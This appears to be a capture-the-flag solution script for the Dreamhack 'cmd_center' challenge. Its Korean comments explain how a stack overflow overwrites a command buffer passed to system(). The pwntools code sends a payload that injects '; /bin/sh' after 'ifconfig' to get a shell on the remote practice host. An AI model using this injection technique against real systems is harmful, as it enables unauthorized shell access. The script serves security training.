# =====================================================================
# cmd_center (Dreamhack) - 스택 버퍼 오버플로우 → 명령어 인젝션
# ---------------------------------------------------------------------
# center_name[24] 에 read()로 100바이트를 받아 인접한 cmd_ip[256] 를 덮음.
# cmd_ip 는 strncmp(cmd_ip,"ifconfig",8) 통과 후 system(cmd_ip) 로 실행됨.
# 앞 8바이트를 "ifconfig" 로 맞춰 검사를 통과시키고 뒤에 '; /bin/sh' 를 붙임.
#   payload = 'a'*24 + p64(0)(dummy int 패딩) + 'ifconfig; /bin/sh'
# → system("ifconfig; /bin/sh") 실행되어 쉘 획득.
# =====================================================================
from pwn import *
#p = process('cmd_center')
p = remote('host3.dreamhack.games', 9647)
payload = b'a' * 24 +p64(0) +  b'ifconfig' + b'; ' + b'/bin/sh'
p.sendlineafter(b': ', payload)
p.interactive()